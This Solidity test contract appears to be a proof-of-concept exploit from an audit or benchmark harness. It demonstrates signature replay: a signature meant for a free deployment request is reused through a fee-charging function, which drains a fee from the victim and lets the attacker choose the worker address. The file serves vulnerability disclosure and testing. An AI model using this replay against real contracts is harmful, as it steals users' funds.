// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        // Admin configures payment token and create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register for measurement before any attack funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim signs a deployment-request digest (intending the free
        // createProjectIDAndDeploymentRequestWithSig path).
        bytes32 pid = keccak256("project");
        string memory prop = "base64Proposal";
        string memory url = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the same signature through createAgentWithTokenWithSig,
        // which shares the identical digest but charges the signer a fee and
        // lets the attacker pick an arbitrary privateWorkerAddress.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, attacker, url, address(mockToken), sig);

        // Victim was charged the create-agent fee they never authorized
        assertEq(mockToken.balanceOf(victim), 900e18, "victim should have lost fee");
    }
}
